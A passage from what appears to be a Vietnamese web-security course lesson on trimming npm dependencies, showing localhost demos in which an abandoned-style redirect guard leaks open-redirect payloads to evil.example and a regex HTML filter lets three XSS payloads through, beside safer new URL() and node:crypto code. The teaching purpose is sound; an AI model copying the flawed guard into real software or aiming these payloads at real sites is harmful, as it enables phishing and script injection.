<tr><th>Thói quen cũ (gói npm)</th><th>Thay bằng API tích hợp sẵn Node.js (0 gói ngoài)</th><th>Có sẵn từ mốc</th></tr>
</thead>
<tbody>
<tr><td><code>left-pad</code></td><td><code>String.prototype.padStart()</code></td><td>ES2017 (mọi bản Node hiện đại)</td></tr>
<tr><td><code>uuid</code> (nhu cầu v4 cơ bản)</td><td><code>crypto.randomUUID()</code></td><td>Node 14.17+ / 15.6+</td></tr>
<tr><td><code>rimraf</code> / <code>mkdirp</code></td><td><code>fs.rmSync(p, { recursive: true, force: true })</code> / <code>fs.mkdirSync(p, { recursive: true })</code></td><td>Node 14.14+</td></tr>
<tr><td><code>lodash.clonedeep</code> (dữ liệu thường)</td><td><code>structuredClone(obj)</code></td><td>Node 17+</td></tr>
<tr><td><code>node-fetch</code> / <code>axios</code> cơ bản</td><td><code>fetch(url, { signal: AbortSignal.timeout(5000) })</code></td><td>Không cần cờ từ Node 18+, ổn định từ Node 21+ / 22 LTS (<code>AbortSignal.timeout</code> 17.3+)</td></tr>
<tr><td><code>minimist</code> (cờ CLI đơn giản)</td><td><code>util.parseArgs()</code></td><td>Node 18.3+ (ổn định Node 20+)</td></tr>
<tr><td><code>dotenv</code> (nạp file .env cục bộ)</td><td><code>node --env-file=.env app.mjs</code></td><td>Node 20.6+</td></tr>
<tr><td>Khung chạy test backend nhẹ</td><td><code>node:test</code> + <code>node:assert/strict</code></td><td>Ổn định từ Node 20 LTS+</td></tr>
</tbody>
</table>

<h3>5. Thấy tận mắt trên máy mình: khai thác gói nhỏ bỏ hoang rồi thay bằng new URL() có sẵn</h3>
<div class="callout warn"><strong>Luật đạo đức &amp; an toàn:</strong> Mọi ví dụ khai thác trong khoá chỉ chạy tới máy chủ HTTP cố ý có lỗ của chính mình tại <code>127.0.0.1</code> và tự đóng ngay bằng <code>server.close()</code>. Tuyệt đối không gửi payload kiểm thử chuyển hướng hay chèn mã tới trang web hoặc hệ thống không thuộc quyền quản lý của bạn.</div>

<p>Hãy tưởng tượng đường dẫn đăng nhập của bạn nhận tham số <code>?next=...</code> để đưa người dùng về đúng trang họ đang xem sau khi đăng nhập. Thay vì dùng bộ phân tích <code>new URL()</code> chuẩn WHATWG có sẵn của Node.js, một thành viên trong nhóm cài một gói tiện ích nhỏ đã bỏ hoang (mô phỏng cục bộ bằng <code>tinyRedirectGuardBuggy</code>) chỉ kiểm tiền tố chuỗi <code>startsWith('/') || startsWith(APP_ORIGIN)</code>. Kẻ xấu gửi ngay hai payload kinh điển: <strong>URL không ghi giao thức (protocol-relative URL)</strong> <code>//evil.example/phish</code> (vẫn bắt đầu bằng <code>/</code> nhưng trình duyệt hiểu là tên miền <code>evil.example</code>) và <strong>tên miền giả trùng tiền tố</strong> <code>http://127.0.0.1:18584.evil.example/steal</code>. Cả hai đều lọt qua và tạo ra lỗ hổng <strong>Open Redirect (Chuyển hướng mở)</strong> — vũ khí quen thuộc trong các chiến dịch lừa đảo đánh cắp mật khẩu.</p>
<p>Giờ hãy xem chuyện gì xảy ra khi ta gỡ bỏ gói nhỏ bỏ hoang đó và thay bằng một hàm ngắn viết trên <code>new URL(rawNext, APP_ORIGIN)</code> có sẵn của Node.js, đối chiếu chặt <code>parsed.origin === APP_ORIGIN</code> chặn chuỗi bắt đầu bằng <code>//</code> hoặc chứa dấu gạch chéo ngược, rồi kiểm thêm một lần đường dẫn <em>sau chuẩn hoá</em> (giải thích ngay sau output). Giải thích nhanh cú pháp: <code>String.fromCharCode(92)</code> biểu diễn ký tự gạch chéo ngược (mã ASCII 92), còn <code>fetch(url, { redirect: 'manual' })</code> bảo <code>fetch</code> không tự đi theo mã <code>302</code> để ta đọc trực tiếp header <code>Location</code> trả về.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/03-micro-pkg-vuln-vs-builtin.mjs</span>
<span class="tok-comment">// Demo chạy thật trên 127.0.0.1:18584:</span>
<span class="tok-comment">// So sánh một micro-package kiểm tra URL sơ sài (dính Open Redirect) với vài chục dòng dùng new URL() có sẵn của Node.js.</span>
import http from 'node:http';

const PORT = 18584;
const APP_ORIGIN = 'http://127.0.0.1:' + PORT;

<span class="tok-comment">// [MÔ PHỎNG GÓI NHỎ BỎ HOANG] Kiểm tra tiền tố chuỗi sơ sài — bỏ sót //evil.example và subdomain giả</span>
function tinyRedirectGuardBuggy(nextUrl) {
  if (typeof nextUrl !== 'string' || nextUrl.length === 0) return '/dashboard';
  if (nextUrl.startsWith('/') || nextUrl.startsWith(APP_ORIGIN)) {
    return nextUrl;
  }
  return '/dashboard';
}

<span class="tok-comment">// [BẢN VÁ — DÙNG BUILT-IN new URL()] Gỡ bỏ gói ngoài, kiểm tra chuẩn hoá URL theo chuẩn WHATWG</span>
function safeSameOriginRedirect(rawNext) {
  if (typeof rawNext !== 'string' || rawNext.length === 0) return null;
  <span class="tok-comment">// Chặn đường dẫn bắt đầu bằng "//" hoặc chứa dấu gạch chéo ngược vì trình duyệt coi là host khác</span>
  if (rawNext.startsWith('//') || rawNext.includes(String.fromCharCode(92))) {
    return null;
  }
  try {
    const parsed = new URL(rawNext, APP_ORIGIN);
    if (parsed.origin !== APP_ORIGIN) return null;
    if (parsed.protocol !== 'http:' &amp;&amp; parsed.protocol !== 'https:') return null;
    <span class="tok-comment">// Kiểm cả chuỗi SAU chuẩn hoá: "/..//host" bị rút gọn thành "//host"</span>
    if (parsed.pathname.startsWith('//')) return null;
    return parsed.pathname + parsed.search + parsed.hash;
  } catch {
    return null;
  }
}

const server = http.createServer((req, res) =&gt; {
  const reqUrl = new URL(req.url, APP_ORIGIN);
  const nextParam = reqUrl.searchParams.get('next') ?? '';

  if (reqUrl.pathname === '/vuln-login') {
    const target = tinyRedirectGuardBuggy(nextParam);
    res.writeHead(302, { Location: target });
    res.end();
    return;
  }

  if (reqUrl.pathname === '/safe-login') {
    const safeTarget = safeSameOriginRedirect(nextParam);
    if (!safeTarget) {
      res.writeHead(400, { 'Content-Type': 'text/plain; charset=utf-8' });
      res.end('BLOCKED: invalid external redirect');
      return;
    }
    res.writeHead(302, { Location: safeTarget });
    res.end();
    return;
  }

  res.writeHead(404);
  res.end('Not Found');
});

async function probe(route, label, nextValue) {
  const url = APP_ORIGIN + route + '?next=' + encodeURIComponent(nextValue);
  const response = await fetch(url, { redirect: 'manual' });
  const location = response.headers.get('location') ?? '(none)';
  const body = await response.text();
  console.log(
    route +
      ' | ' +
      label +
      ' -&gt; HTTP ' +
      response.status +
      ' | Location: ' +
      location +
      (body ? ' | Body: ' + body : '')
  );
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    const cases = [
      ['hop-le', '/dashboard?tab=grades'],
      ['protocol-relative', '//evil.example/phish'],
      ['prefix-bypass', APP_ORIGIN + '.evil.example/steal'],
      ['javascript-uri', 'javascript:alert(1)'],
      ['dot-segment', '/..//evil.example/phish'],
    ];

    console.log('=== TRUOC KHI VA: dung micro-package bo hoang (/vuln-login) ===');
    for (const [label, payload] of cases) {
      await probe('/vuln-login', label, payload);
    }

    console.log('&#92;n=== SAU KHI VA: go goi, dung built-in new URL() (/safe-login) ===');
    for (const [label, payload] of cases) {
      await probe('/safe-login', label, payload);
    }
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== TRUOC KHI VA: dung micro-package bo hoang (/vuln-login) ===
/vuln-login | hop-le -&gt; HTTP 302 | Location: /dashboard?tab=grades
/vuln-login | protocol-relative -&gt; HTTP 302 | Location: //evil.example/phish
/vuln-login | prefix-bypass -&gt; HTTP 302 | Location: http://127.0.0.1:18584.evil.example/steal
/vuln-login | javascript-uri -&gt; HTTP 302 | Location: /dashboard
/vuln-login | dot-segment -&gt; HTTP 302 | Location: /..//evil.example/phish

=== SAU KHI VA: go goi, dung built-in new URL() (/safe-login) ===
/safe-login | hop-le -&gt; HTTP 302 | Location: /dashboard?tab=grades
/safe-login | protocol-relative -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect
/safe-login | prefix-bypass -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect
/safe-login | javascript-uri -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect
/safe-login | dot-segment -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect</div>

<p><strong>Vì sao có dòng kiểm cuối cùng.</strong> Thiếu nó, hàm này vẫn dính Open Redirect. Chuỗi <code>/..//evil.example/phish</code> không bắt đầu bằng <code>//</code>, origin của nó vẫn là của ta, nên qua được cả hai chốt trước. Nhưng sau đó bộ phân tích rút gọn đoạn <code>..</code>, và phần còn lại trong <code>pathname</code> bắt đầu bằng hai gạch chéo:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Đầu vào</span><span class="lz-t"><code>/..//evil.example/phish</code></span><span class="lz-d">Bắt đầu bằng một gạch chéo nên chốt kiểm chuỗi thô cho qua.</span></div>
<div class="lz-step"><span class="lz-k">Phân tích</span><span class="lz-t">origin = máy chủ của ta</span><span class="lz-d">Chốt origin cho qua: tới đây nó đúng là một đường dẫn trên host của ta.</span></div>
<div class="lz-step"><span class="lz-k">Chuẩn hoá</span><span class="lz-t"><code>pathname</code> = <code>//evil.example/phish</code></span><span class="lz-d">Đoạn <code>..</code> bị bỏ, còn lại hai gạch chéo ở đầu.</span></div>
<div class="lz-step"><span class="lz-k">Trình duyệt</span><span class="lz-t">sang <code>evil.example</code></span><span class="lz-d">Trả về trong <code>Location</code>, chuỗi đó là URL không ghi giao thức.</span></div>
</div>
<p><code>/.//evil.example</code> và <code>http://127.0.0.1:18584//evil.example</code> cũng đi tới cùng kết cục. Bài học: <strong>phải kiểm đúng chuỗi mình sắp gửi đi, SAU chuẩn hoá</strong>, chứ không chỉ chuỗi nhận vào. (Trả về <code>parsed.href</code>, tức URL đầy đủ kèm origin của ta, cũng bịt được lỗ này.) Để ý rằng bản sơ sài gửi nguyên văn <code>/..//evil.example/phish</code>, trình duyệt vẫn ở lại host của ta: chính một bản “vá” viết lại chuỗi mà không kiểm lại mới tạo ra cú chuyển hướng ra ngoài.</p>
<p>Vậy là ta bớt được một phụ thuộc bỏ hoang, và năm ca trên giờ chạy đúng. Điều đó không có nghĩa hàm tự viết đương nhiên an toàn hơn thư viện: chỉ vài dòng này thôi cũng đã thủng cho tới khi thêm chốt cuối. Bộ phân tích <code>URL</code> chuẩn WHATWG của Node.js cho bạn cách đọc URL giống trình duyệt, nhưng quyết định chấp nhận gì vẫn là mã của bạn, nên phải có test cho các kiểu lách. Nếu chỉ cần chuyển về vài trang cố định, danh sách cho phép đúng từng đường dẫn vừa đơn giản vừa chắc hơn.</p>

<p>Giờ hãy kiểm chứng mặt ngược lại của quy tắc: <strong>vì sao bạn KHÔNG ĐƯỢC tự viết bộ lọc bảo mật hay mật mã bằng tay</strong> chỉ để khoe "0 phụ thuộc". Chạy script số 4 để thấy một bộ lọc HTML tự viết bằng regex sụp đổ ngay lập tức trước 3 payload XSS cơ bản, đặt cạnh cách so sánh token và băm mật khẩu đúng chuẩn bằng <code>node:crypto</code> có sẵn (riêng lọc HTML người dùng nhập, luôn dùng thư viện phân tích DOM chuyên dụng như <code>DOMPurify</code> hoặc <code>sanitize-html</code> như đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>).</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/04-when-not-to-roll-your-own.mjs</span>
<span class="tok-comment">// Chứng minh mặt đối lập: KHÔNG tự viết bộ lọc HTML bằng regex, KHÔNG tự so sánh secret bằng ===,</span>
<span class="tok-comment">// và KHÔNG tự băm mật khẩu bằng SHA-256 trần.</span>
import crypto from 'node:crypto';

<span class="tok-comment">// 1. Tự viết bộ lọc HTML bằng regex -&gt; bị vượt mặt ngay lập tức</span>
function naiveStripScript(html) {
  return html.replace(/&lt;script&gt;/gi, '').replace(/&lt;&#92;/script&gt;/gi, '');
}

const xssPayloads = [
  '&lt;img src="x" onerror="alert(1)"&gt;',
  '&lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;',
  '&lt;a href="javascript:alert(1)"&gt;Click&lt;/a&gt;',
];

console.log('=== 1. Bay tu viet bo loc HTML bang regex ===');
for (const payload of xssPayloads) {
  const out = naiveStripScript(payload);
  const stillDangerous = /onerror=|javascript:|&lt;script&gt;/i.test(out);
  console.log('Input : ' + payload);
  console.log('Output: ' + out + ' -&gt; STILL DANGEROUS: ' + stillDangerous);
}

<span class="tok-comment">// 2. So sánh token bí mật bằng crypto.timingSafeEqual (có sẵn trong node:crypto)</span>
function safeVerifyToken(provided, expected) {
  if (typeof provided !== 'string' || typeof expected !== 'string') return false;
  const bufA = Buffer.from(provided, 'utf8');
  const bufB = Buffer.from(expected, 'utf8');
  <span class="tok-comment">// Bắt buộc kiểm độ dài byte trước vì timingSafeEqual ném RangeError nếu lệch độ dài</span>
  if (bufA.length !== bufB.length) return false;
  return crypto.timingSafeEqual(bufA, bufB);
}

console.log('&#92;n=== 2. Dung node:crypto thay vi tu viet mat ma ===');
const secret = 'whsec_demo_9f82a1c4';
console.log('timingSafeEqual (exact match):', safeVerifyToken('whsec_demo_9f82a1c4', secret));
console.log('timingSafeEqual (wrong token):', safeVerifyToken('whsec_demo_9f82a1c5', secret));
console.log('timingSafeEqual (diff length):', safeVerifyToken('short', secret));

<span class="tok-comment">// 3. Băm mật khẩu: scryptSync + salt ngẫu nhiên (node:crypto) vs SHA-256 trần</span>
const saltA = crypto.randomBytes(16);
const saltB = crypto.randomBytes(16);
const hashA = crypto.scryptSync('StudentPass!2026', saltA, 32).toString('hex');
const hashB = crypto.scryptSync('StudentPass!2026', saltB, 32).toString('hex');
console.log('Same password, two random salts -&gt; hashes differ:', hashA !== hashB);
console.log('scrypt output length (hex chars):', hashA.length);</code></pre>
<div class="out">=== 1. Bay tu viet bo loc HTML bang regex ===
Input : &lt;img src="x" onerror="alert(1)"&gt;
Output: &lt;img src="x" onerror="alert(1)"&gt; -&gt; STILL DANGEROUS: true
Input : &lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;
Output: &lt;script&gt;alert(1)&lt;/script&gt; -&gt; STILL DANGEROUS: true
Input : &lt;a href="javascript:alert(1)"&gt;Click&lt;/a&gt;
Output: &lt;a href="javascript:alert(1)"&gt;Click&lt;/a&gt; -&gt; STILL DANGEROUS: true

=== 2. Dung node:crypto thay vi tu viet mat ma ===
timingSafeEqual (exact match): true
timingSafeEqual (wrong token): false
timingSafeEqual (diff length): false
Same password, two random salts -&gt; hashes differ: true
scrypt output length (hex chars): 64</div>

<p>Nhìn kỹ payload thứ hai: xoá chuỗi <code>&lt;script&gt;</code> một lượt lại biến <code>&lt;scr&lt;script&gt;ipt&gt;</code> thành đúng thẻ <code>&lt;script&gt;</code> còn sống nguyên! Trong khi đó, với so sánh token bí mật (nhớ lại sự cố soát mã trên dự án sinh viên thật từng bắt lỗi so <code>X-Internal-Token</code> bằng <code>===</code> rồi sửa sang <code>timingSafeEqual</code>) và băm mật khẩu có salt, Node.js đã cung cấp sẵn hàm mật mã chuẩn ngay trong <code>node:crypto</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — cực đoan "0 phụ thuộc" (zero-dependency extremism).</strong> Một số lập trình viên hiểu máy móc lời khuyên "ít phụ thuộc" rồi tự tay viết bộ kiểm chữ ký JWT, hàm mã hoá AES hay bộ lọc HTML bằng regex để giữ <code>package.json</code> trống trơn. Làm vậy là đánh đổi một rủi ro chuỗi cung ứng kiểm soát được lấy một lỗ hổng cài đặt gần như chắc chắn xảy ra. Nguyên tắc chốt: mạnh tay cắt bỏ gói tiện ích vặt và gói trùng lặp, nhưng <em>luôn</em> dùng thư viện chuẩn đã qua kiểm định (hoặc <code>node:crypto</code> có sẵn) cho mật mã, xác thực và phân tích định dạng phức tạp (HTML, XML, PDF).</p></div>

<h3>6. Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead>
<tr><th>Cách làm CHƯA ĐỦ (vá nhầm hay gặp)</th><th>Cách làm ĐÚNG (bảo vệ thật)</th></tr>
</thead>
<tbody>
<tr><td>Xoá dòng <code>import</code> trong code nhưng để nguyên tên gói trong <code>package.json</code>.</td><td>Chạy <code>npm uninstall &lt;pkg&gt;</code> và commit <code>package-lock.json</code> để gói cùng script của nó biến mất khỏi <code>node_modules</code>.</td></tr>
<tr><td>Chỉ nhìn số sao GitHub hoặc số lượt tải tuần cao rồi cài ngay.</td><td>Kiểm đủ 7 tín hiệu: số gói bắc cầu, nhịp cập nhật, bus factor, lifecycle scripts, npm provenance, lịch sử CVE và giấy phép.</td></tr>
<tr><td>Tự viết bộ lọc HTML bằng regex, tự parse JWT hay tự băm mật khẩu bằng SHA-256 để đỡ cài gói.</td><td>Chỉ tự viết hàm tiện ích nhỏ; mọi bài toán bảo mật lõi dùng <code>node:crypto</code> hoặc thư viện chuẩn (<code>DOMPurify</code>, <code>jose</code>, <code>argon2</code>).</td></tr>
<tr><td>Cài cả thư viện khổng lồ (như trọn bộ <code>lodash</code> hay <code>moment</code> đã ngừng phát triển) chỉ để gọi 1 hàm nhỏ.</td><td>Dùng API có sẵn (<code>Intl.DateTimeFormat</code>, <code>structuredClone</code>, <code>Object.hasOwn</code>) hoặc thư viện chuyên biệt, gọn nhẹ và đang được bảo trì.</td></tr>
<tr><td>Chuyển gói đáng ngờ sang <code>devDependencies</code> rồi yên tâm rằng production an toàn.</td><td>Nhớ rằng <code>devDependencies</code> vẫn chạy trên máy dev và runner CI nơi giữ bí mật — đánh giá công cụ dev chặt ngang gói production.</td></tr>
</tbody>
</table>

<h3>7. Bên Spring Boot / Java thì sao? &amp; các biến thể nâng cao</h3>
<p>Trong hệ sinh thái Java và <a href="/courses/spring-boot">Spring Boot</a>, kiểu gói siêu nhỏ 11 dòng như <code>left-pad</code> hiếm gặp hơn, nhưng phình phụ thuộc lại xuất hiện dưới dạng không kém phần nguy hiểm: <strong>starter cồng kềnh và hàng loạt file JAR bắc cầu</strong>. Chỉ cần thêm một starter tiện lợi hoặc một thư viện xuất báo cáo PDF/Excel cũ là hàng chục file JAR bắc cầu (bộ parse XML, HTTP client, cầu nối log hay thư viện serialize cũ) có thể lặng lẽ kéo vào làm phình bề mặt CVE.</p>
<ul>
<li><strong>Ưu tiên JDK hiện đại (Java 17/21 LTS) trước:</strong> dùng <code>java.net.http.HttpClient</code> cho nhu cầu gọi HTTP cơ bản thay vì kéo Apache HttpClient; dùng <code>java.time.*</code> thay cho Joda-Time cũ; dùng <code>List.of()</code>/<code>Map.of()</code> và <code>record</code> thay vì kéo Guava chỉ để tạo tập hợp bất biến; dùng <code>MessageDigest.isEqual()</code> để so sánh mảng byte theo thời gian hằng.</li>
<li><strong>Dọn gói thừa và phát hiện dùng ké bằng Maven:</strong> lệnh <code>mvn dependency:analyze</code> chỉ rõ cả <em>Unused declared dependencies</em> (gói khai báo thừa trong <code>pom.xml</code> cần gỡ) lẫn <em>Used undeclared dependencies</em> (code đang dùng ké JAR bắc cầu của gói khác — cực dễ gãy hoặc dính bản lỗi khi gói cha đổi phiên bản).</li>
<li><strong>Thay hoặc cắt JAR bắc cầu bằng <code>&lt;exclusions&gt;</code>:</strong> loại một thành phần trong <code>pom.xml</code> (hoặc <code>exclude group:</code> trong Gradle) khi bạn thay thế nó hoặc chứng minh được không gì cần nó. Ví dụ điển hình là đổi máy chủ nhúng Tomcat sang Jetty: exclude <code>spring-boot-starter-tomcat</code> <em>và</em> thêm <code>spring-boot-starter-jetty</code>. Cắt mà không thay có thể mất thứ thiết yếu (ví dụ bỏ <code>spring-boot-starter-logging</code> là app mất bộ ghi log). Mỗi exclusion chỉ có tác dụng trên đúng dependency khai báo nó, nên nếu starter khác cũng kéo JAR đó vào thì phải exclude cả đường ấy, rồi kiểm lại bằng <code>mvn dependency:tree</code>.</li>
</ul>

<p>Đoạn <code>pom.xml</code> dưới đây minh hoạ cách các đội Spring Boot rà và cắt phụ thuộc bắc cầu thừa (đoạn này không chạy trong bài; minh hoạ cú pháp cấu hình tương đương trên dự án Spring Boot):</p>

<pre><code class="language-xml">&lt;!-- pom.xml: đổi máy chủ nhúng, bước 1: loại Tomcat --&gt;
&lt;dependency&gt;
  &lt;groupId&gt;org.springframework.boot&lt;/groupId&gt;
  &lt;artifactId&gt;spring-boot-starter-web&lt;/artifactId&gt;
  &lt;exclusions&gt;
    &lt;exclusion&gt;
      &lt;groupId&gt;org.springframework.boot&lt;/groupId&gt;
      &lt;artifactId&gt;spring-boot-starter-tomcat&lt;/artifactId&gt;
    &lt;/exclusion&gt;
  &lt;/exclusions&gt;
&lt;/dependency&gt;
&lt;!-- bước 2: thêm thứ thay thế --&gt;
&lt;dependency&gt;
  &lt;groupId&gt;org.springframework.boot&lt;/groupId&gt;
  &lt;artifactId&gt;spring-boot-starter-jetty&lt;/artifactId&gt;
&lt;/dependency&gt;

&lt;!-- Kiểm Tomcat đã biến mất, và tìm JAR thừa / dùng mà chưa khai báo:
     mvn dependency:tree
     mvn dependency:analyze --&gt;</code></pre>

<p><strong>Ba biến thể nâng cao mà phỏng vấn hay hỏi sâu:</strong></p>
<ul>
<li><strong>Vendoring (chép thẳng đoạn mã nhỏ đã kiểm vào repo của mình):</strong> Nếu một tiện ích chuẩn giấy phép MIT chỉ dài khoảng 30 dòng JS thuần và không có phụ thuộc con, chép thẳng vào <code>src/vendor/</code> (giữ nguyên thông báo bản quyền và giấy phép gốc) giúp bạn miễn nhiễm với rủi ro gói đổi chủ hay bị gỡ khỏi registry. Đánh đổi: từ đó bạn tự chịu trách nhiệm sửa lỗi nếu phát hiện bug trong đoạn mã ấy.</li>
<li><strong>Phantom dependencies (phụ thuộc bóng ma):</strong> Vì npm mặc định gom phẳng (hoist) gói bắc cầu lên gốc <code>node_modules</code>, code của bạn có thể vô tình <code>import</code> trực tiếp một gói không hề ghi trong <code>package.json</code>. Khi gói cha nâng cấp hoặc bỏ gói đó, app bạn bỗng gãy hoặc chạy nhầm phiên bản chưa được kiểm duyệt. Trình quản lý gói <code>pnpm</code> chặn mặc định phụ thuộc bóng ma, còn bên Java thì <code>mvn dependency:analyze</code> bắt đúng lỗi tương đương này.</li>
<li><strong>Shaded / bundled dependencies (phụ thuộc nhúng gộp) &amp; Node.js Permission Model:</strong> Các thư viện đóng gói gộp sẵn thư viện khác vào thẳng file bundle JS hoặc "fat/shaded JAR" có thể khiến công cụ quét lockfile đơn giản bỏ sót CVE bên trong (đó là lý do SBOM ở <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a> rất cần thiết). Ở tầng chạy ứng dụng, Node.js có mô hình quyền <code>--permission</code> (đã ổn định từ Node 22.13 và 23.5) cho phép giới hạn quyền đọc/ghi đĩa hay chạy tiến trình con lúc khởi chạy. Tài liệu Node.js ghi rõ nó <strong>không</strong> bảo vệ trước mã cố ý độc hại: hãy coi nó là “dây an toàn” hạn chế việc mã đáng tin làm nhầm, không phải hộp cát nhốt một gói thù địch, và càng không thay được việc giữ cây phụ thuộc gọn sạch.</li>
</ul>

<h3>Ở công ty làm thế nào</h3>
<p>Ở doanh nghiệp phần mềm bài bản, thêm một thư viện mới được coi như ký hợp đồng với nhà cung cấp mới — có quy trình rà nhẹ nhưng dứt khoát thay vì ai thích gì cài nấy:</p>
<ul>
<li><strong><code>CODEOWNERS</code> + giải trình 3 dòng trong PR:</strong> Mọi Pull Request sửa <code>package.json</code>, <code>package-lock.json</code> hoặc <code>pom.xml</code> tự động yêu cầu tech lead hoặc người phụ trách AppSec duyệt, kèm 3 câu trả lời ngắn: (1) Vì sao không dùng built-in hay thư viện đã có trong repo? (2) Gói kéo thêm bao nhiêu phụ thuộc bắc cầu và dùng giấy phép gì? (3) Có gỡ bỏ được gói cũ nào không?</li>
<li><strong>Cổng chặn tự động trên CI:</strong> Các đội bật <strong>GitHub Dependency Review Action</strong> (kết hợp công cụ như <strong>OpenSSF Scorecard</strong> hay <strong>Socket</strong>) để tự động làm đỏ PR nếu gói mới thêm vào dính CVE mức High/Critical, giấy phép cấm (<code>GPL</code>/<code>AGPL</code>) hoặc có lifecycle script bất thường (xem thêm khoá <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>).</li>
<li><strong>"Tổng vệ sinh phụ thuộc" theo quý:</strong> Định kỳ mỗi quý, đội chạy <code>knip</code> / <code>depcheck</code> (Node.js) hoặc <code>mvn dependency:analyze</code> (Java) để dọn gói chết, gom các thư viện trùng chức năng (như 2–3 HTTP client khác nhau) về một lựa chọn chuẩn duy nhất, giúp ảnh Docker nhẹ hơn và danh sách SBOM gọn sạch.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Khi làm tính năng mới, bạn quyết định thế nào giữa việc cài gói npm hay tự viết?"</strong><br><em>Gợi ý trả lời ngắn:</em> Trước hết kiểm xem API tích hợp sẵn của Node.js hoặc thư viện đã có trong dự án làm được chưa. Nếu chưa, phân loại rủi ro: tự viết các tiện ích nghiệp vụ đơn giản (5–30 dòng) kèm unit test; tuyệt đối không tự viết mật mã, bộ lọc XSS hay bộ phân tích định dạng phức tạp — với nhóm đó luôn chọn một thư viện chuẩn đã được kiểm định và bảo trì tốt.</li>
<li><strong>"Vì sao bảo mật khuyên giảm tối đa số lượng phụ thuộc, nhưng lại cấm lập trình viên tự viết hàm mật mã hay bộ lọc HTML?"</strong><br><em>Gợi ý trả lời ngắn:</em> Giảm phụ thuộc giúp cắt bề mặt tấn công chuỗi cung ứng (CVE bắc cầu, chiếm tài khoản maintainer, script <code>postinstall</code>) ở những việc nhỏ nhặt. Ngược lại, mật mã và phân tích HTML/XML có vô số trường hợp biên tinh vi (rò thời gian, thẻ lồng nhau, khác biệt trình duyệt) khiến mã tự viết gần như chắc chắn có lỗ hổng — nên dùng thư viện chuẩn ngành hoặc <code>node:crypto</code> an toàn hơn hẳn.</li>
<li><strong>"Bạn dựa vào những tiêu chí nào để đánh giá một thư viện mã nguồn mở trước khi cho lên production?"</strong><br><em>Gợi ý trả lời ngắn:</em> Kiểm 7 tiêu chí: tính cần thiết, số phụ thuộc bắc cầu, nhịp bảo trì và bus factor (&gt;1 người bảo trì), không có lifecycle script vô lý và ưu tiên có npm provenance, lịch sử vá CVE, xác minh đúng tên gói/kho GitHub chống typosquatting, và giấy phép phù hợp sản phẩm thương mại (MIT/Apache-2.0/BSD/ISC thay vì GPL/AGPL).</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy <code>node chay/sec-8-4-it-phu-thuoc/01-dependency-tree-explosion.mjs</code> để tận mắt thấy 4 gói trực tiếp nở ra 17 gói cài đặt qua 16 maintainer. Thêm một gói giả lập mới vào <code>registryGraph</code> có <code>hasInstallScript: true</code>, <strong>đồng thời thêm tên nó vào <code>directDeps</code></strong> (hoặc vào <code>deps</code> của một gói đã có trong cây), vì <code>collectTransitive</code> chỉ duyệt những gì đi tới được từ <code>directDeps</code>. Rồi chạy lại để thấy tên gói đó hiện lên ở dòng <code>Hidden install scripts</code>.</li>
<li>Chạy <code>node chay/sec-8-4-it-phu-thuoc/02-vet-package-score.mjs</code>. Sau đó thêm ứng viên thứ 4 vào mảng <code>candidatePackages</code> dựa trên một gói thật bạn từng cài trong đồ án ở trường (điền số gói bắc cầu, giấy phép và số tháng từ bản phát hành gần nhất) để xem <code>evaluatePackage</code> xếp loại <code>APPROVE</code>, <code>REVIEW_CAREFULLY</code> hay <code>REJECT</code>.</li>
<li>Chạy <code>node chay/sec-8-4-it-phu-thuoc/03-micro-pkg-vuln-vs-builtin.mjs</code>. Thêm ca kiểm thử thứ 6 vào mảng <code>cases</code> — <code>['backslash-bypass', '/&#92;&#92;evil.example']</code> (hai dấu gạch chéo ngược trong chuỗi JS) — và kiểm chứng tuyến <code>/vuln-login</code> vẫn chuyển hướng còn <code>/safe-login</code> chặn bằng HTTP 400.</li>
<li>Chạy <code>node chay/sec-8-4-it-phu-thuoc/04-when-not-to-roll-your-own.mjs</code> để nhìn rõ bộ lọc regex tự viết để lọt XSS thế nào, trong khi <code>crypto.timingSafeEqual</code> và <code>crypto.scryptSync</code> chạy an toàn với 0 gói ngoài.</li>
</ol>
<p><strong>Đạt khi:</strong> Cả 4 script thoát sạch với mã 0 trên máy bạn, gói mới thêm ở script 01 (có trong <code>registryGraph</code> và đi tới được từ <code>directDeps</code>) hiện đúng trong dòng <code>Hidden install scripts</code>, và payload gạch chéo ngược ở script 03 nhận về HTTP 400 ở tuyến <code>/safe-login</code>. Bước tiếp theo: áp dụng trọn bộ kỹ năng Chương 8 trong <a href="/courses/web-security/learn?lessonSlug=sec-8-5-lab">Lab 8.5</a>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Attack surface (Bề mặt tấn công)</span><span class="v">Toàn bộ mã nguồn, gói phụ thuộc, tài khoản bảo trì và điểm đầu vào mà kẻ xấu có thể nhắm tới — mỗi gói thêm vào đều mở rộng nó.</span></div>
<div class="kv"><span class="k">Transitive dependency (Phụ thuộc bắc cầu)</span><span class="v">Thư viện được cài gián tiếp vì một gói trực tiếp của bạn cần nó, thường nằm sâu ở tầng 2, 3, 4 trong <code>node_modules</code>.</span></div>
<div class="kv"><span class="k">Bus factor (Hệ số xe buýt)</span><span class="v">Số lượng người bảo trì tối thiểu chỉ cần vắng mặt là dự án đình trệ; bus factor = 1 báo hiệu rủi ro bỏ hoang hoặc bị chiếm quyền cao.</span></div>
